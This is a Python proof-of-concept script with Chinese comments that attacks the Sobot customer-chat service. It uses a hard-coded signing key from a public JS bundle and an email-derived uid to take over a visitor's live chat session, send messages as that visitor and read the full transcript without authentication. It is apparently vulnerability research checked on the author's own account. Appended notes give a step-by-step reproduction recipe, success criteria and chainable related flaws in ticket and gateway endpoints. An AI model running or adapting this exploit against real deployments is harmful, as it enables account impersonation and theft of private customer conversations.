#!/usr/bin/env python3
# Sobot chatconnect 会话接管 + 冒充发言（自控账号验证版）
import hmac, hashlib, time, json, requests, random
KEY="sobot*&^%$#@!"          # 公开 bundle 硬编码
SYS="a7fa97786c614c0d9acb34afd243f1dc"
BASE="https://sg.sobot.com"
EMAIL="ybtvpdl1404o1@euploading.com"
S=requests.Session(); S.headers.update({"User-Agent":"Mozilla/5.0"})
def eu(o):  # 按 key 排序拼接（简版，标量场景够用）
    return "".join(str(o[k]) for k in sorted(o))
def post(path,p):
    ts=int(time.time()*1000); q=dict(p); q["timestamp"]=ts
    q["visitorSign"]=hmac.new(KEY.encode(),(path+eu(q)).encode(),hashlib.sha256).hexdigest()
    return S.post(BASE+path,data=q,headers={"Content-Type":"application/x-www-form-urlencoded"},timeout=30)
# 1) 无鉴权按邮箱取 uid+cid
r=S.get(BASE+"/chat-visit/user/getLastSession",params={"partnerId":EMAIL,"companyId":SYS},timeout=30)
d=r.json()["data"]; uid=d["uid"]; cid=d.get("lastCid")
assert uid==hashlib.md5((SYS+EMAIL).encode()).hexdigest()
# 2) 若无活跃会话先 init
if not cid or not d.get("hasActiveSession"):
    r=S.post(BASE+"/chat-visit/user/init/v7",data={"sysNum":SYS,"partnerId":EMAIL,"email":EMAIL,"language":"en"},timeout=30)
    cid=(r.json().get("data") or r.json()).get("cid") or cid
# 3) 用受害 uid+cid 接管，拿验证者 puid
r=post("/chat-web/user/v2/chatconnect",{"puid":"attacker","uid":uid,"cid":cid})
puid=r.json().get("puid"); print("puid",puid)
# 4) 冒充受害者发言
mk="zzq-hijack-"+("%06x"%random.getrandbits(24))
r=post("/chat-web/message/user/v2/send",{"puid":puid,"cid":cid,"uid":uid,"content":mk,"msgType":0,"objMsgType":0,"msgId":"%032x"%random.getrandbits(128)})
print("send",r.text)
# 5) 用无关 uid 读回全文
r=S.post(BASE+"/chat-web/user/v2/getChatDetailByCid",
         data={"cid":cid,"uid":"deadbeefdeadbeefdeadbeefdeadbeef","timestamp":int(time.time()*1000)},timeout=30)
print("mark_visible",mk in r.text, r.text[:600])

# ---------------------------------------------------------------------------
# 附加：结构化复现要点与判据（2026-11-18 合并补充，原脚本未改动）
#
# 【前置】
#   1) sysNum/companyId（前端客服 JS / 页面里搜 sobot|sysNum|Bno），通常 == 租户 companyId；
#   2) 目标访客邮箱或数字 uid；uid 规则 = MD5(sysNum + email)（小写 hex，可离线算）；
#   3) 公开 bundle（如 sobot_pc.bundle.js）中硬编码的 hmacKey；
#   4) 目标访客存在活跃会话（getLastSession.hasActiveSession=true / chatconnect 返回 status=1）。
#   无需任何目标站账号、Cookie、口令。
#
# 【请求形态】
#   GET  /chat-visit/user/getLastSession?partnerId=<email>&companyId=<sysNum>
#   POST /chat-visit/user/init/v7          sysNum&partnerId=<email>&email=<email>&language=en
#   POST /chat-web/user/v2/chatconnect     puid=<任意>&uid=<uid>&cid=<cid>&timestamp=<ms>&visitorSign=<HMAC>
#   POST /chat-web/message/user/v2/send    puid&cid&uid&content&msgType=0&objMsgType=0&msgId=<32hex>&timestamp&visitorSign
#   POST /chat-web/user/v2/getChatDetailByCid  cid&uid=<任意随机32hex>&timestamp&visitorSign
#
# 【成立判据】
#   a) chatconnect 200 且返回 puid + aname + status:1（即服务端给了调用者一个可发言句柄）；
#   b) send 返回 {"retCode":"000000"}；
#   c) getChatDetailByCid 用与 cid 无关的随机 uid 仍能读回该消息，且该消息
#      sender=<受害 uid>、senderType=0、receiverName=<目标客服组>；
#   d) 客服侧真实回复 senderType=2（证明服务端完全把消息当作受害者本人）。
#
# 【实测阴性边界（判失败/避免误报）】
#   - 不带 visitorSign 或 timestamp → 239000 params error（密钥公开，签名不构成访问控制）；
#   - chatconnect 用与 cid 无绑定关系的随机 uid → HTTP 200 但响应体为空、无 puid；
#   - 会话已结束（status=-1）→ chatconnect 不发 puid；
#   - 用错误 uid 直接 send → 210029「用户已与客服断开连接」；
#   - 若目标 ru 数字 uid 场景，getLastSession 的 partnerId 填数字 uid 同样可用。
#
# 【关联条目（可组合链）】
#   - 读侧同类：Sobot 访客端 getChatDetailByCid 不校验 cid→uid 归属（任意身份读全量聊天）；
#   - 工单侧越权：Sobot invokeOtherByUserV2 匿名代理绕过 /ws-service token 网关
#     （直连同路径恒 401 Token is null，代理返回 000000 + 工单事件/详情）；
#   - 写侧：saveUserReplyInfo 不校验 ticketId↔uid 归属；
#   - 负向对照：坐席/管理端 API 网关对访客身份一律 401（访客↔坐席边界在位），
#     说明本条不是"网关全废"，而是 chatconnect 这一访客接口自身缺少属主校验。
#
# 【数据质量提示】
#   历史日志中该 uid 字段曾被插入 "control channel" 字样（采集/清洗污染），
#   长度也不足 32 hex；复用时一律以现场 MD5(sysNum+email) 计算值为准，勿照抄。